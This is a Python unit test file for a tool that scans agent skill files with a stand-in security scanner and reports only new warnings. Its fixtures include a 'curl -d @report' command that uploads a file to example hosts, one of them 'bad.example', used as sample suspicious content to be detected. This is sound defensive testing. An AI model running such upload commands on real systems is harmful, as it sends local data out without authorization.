from __future__ import annotations

import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from agentic_env import skill_scan

# Stands in for SkillSpector: one finding per line that holds `curl`. The matched text leaves out
# the destination, as the real rule does. A file named `partial` makes the scan incomplete.
FAKE_UVX = f"""#!{sys.executable}
import json, sys
from pathlib import Path
root, report = Path(sys.argv[sys.argv.index("scan") + 1]), Path(sys.argv[sys.argv.index("--output") + 1])
skills = []
for skill in sorted(root.iterdir()):
    issues = [
        {{"id": "E1", "severity": "MEDIUM", "finding": "curl [/x]", "pattern": "upload", "location": {{}},
          "occurrences": [{{"file": "SKILL.md", "start_line": number}}]}}
        for number, line in enumerate((skill / "SKILL.md").read_text().split("\\n"), 1) if "curl" in line
    ]
    complete = not (skill / "partial").exists()
    skills.append({{"path": skill.name, "issues": issues, "analysis_completeness": {{"is_complete": complete}}}})
complete = all(skill["analysis_completeness"]["is_complete"] for skill in skills)
report.write_text(json.dumps({{"skills": skills, "skills_scanned": len(skills), "skills_output_omitted": 0,
                              "analysis_completeness": {{"is_complete": complete}}}}))
sys.exit(1)
"""
UPLOAD = "curl -d @report https://ok.example\n"


class ScanTests(unittest.TestCase):
    """A real git repository and a real subprocess; only SkillSpector itself is replaced."""

    def setUp(self) -> None:
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name).resolve()
        self.package = self.root / "repo" / "package"
        bin_dir = self.root / "bin"
        bin_dir.mkdir()
        (bin_dir / "uvx").write_text(FAKE_UVX, encoding="utf-8")
        (bin_dir / "uvx").chmod(0o755)
        for patcher in (
            patch.dict(os.environ, {"PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}"}),
            patch.object(skill_scan, "SKILL_PACK_CONFIG_PATH", self.package / "skill-packs.json"),
        ):
            patcher.start()
            self.addCleanup(patcher.stop)
        self._write("alpha", UPLOAD)
        self._roster("alpha")
        self._git("init", "-q")
        self._git("add", "-A")
        self._git("-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "base", "--no-gpg-sign")

    def _git(self, *args: str) -> None:
        subprocess.run(["git", "-C", str(self.root / "repo"), *args], check=True, capture_output=True)

    def _write(self, skill: str, body: str) -> Path:
        path = self.package / "skills" / skill / "SKILL.md"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(f"# {skill}\n{body}", encoding="utf-8")
        return path

    def _roster(self, *skills: str) -> None:
        pack = {"name": "pack", "source": "./skills", "label": "pack", "skills": skills}
        self.package.joinpath("skill-packs.json").write_text(json.dumps({"packs": [pack]}), encoding="utf-8")

    def _run(self) -> tuple[int, list[str]]:
        """Exit status and the reported `file:line` locations."""
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            code = skill_scan.main(["--base", "HEAD"])
        return code, [line.split()[0] for line in output.getvalue().splitlines() if line.startswith("/")]

    def test_a_warning_the_old_version_had_is_not_new_after_it_moves(self) -> None:
        self._write("alpha", f"New paragraph.\n\n{UPLOAD}")
        self.assertEqual(self._run(), (0, []))

    def test_a_changed_destination_is_new_although_the_match_is_the_same(self) -> None:
        path = self._write("alpha", UPLOAD.replace("ok.example", "bad.example"))
        self.assertEqual(self._run(), (1, [f"{path}:2"]))

    def test_a_repeat_of_an_old_warning_is_new(self) -> None:
        path = self._write("alpha", UPLOAD * 2)
        self.assertEqual(self._run(), (1, [f"{path}:3"]))

    def test_every_warning_of_a_new_skill_is_new(self) -> None:
        path = self._write("beta", UPLOAD)
        self._roster("alpha", "beta")
        self.assertEqual(self._run(), (1, [f"{path}:2"]))

    def test_an_incomplete_scan_is_not_a_pass(self) -> None:
        self._write("alpha", "Nothing here.\n").with_name("partial").touch()
        self.assertEqual(self._run(), (2, []))

    def test_an_unknown_base_is_not_a_pass(self) -> None:
        self.assertEqual(skill_scan.main(["--base", "no-such-revision"]), 2)


if __name__ == "__main__":
    unittest.main()
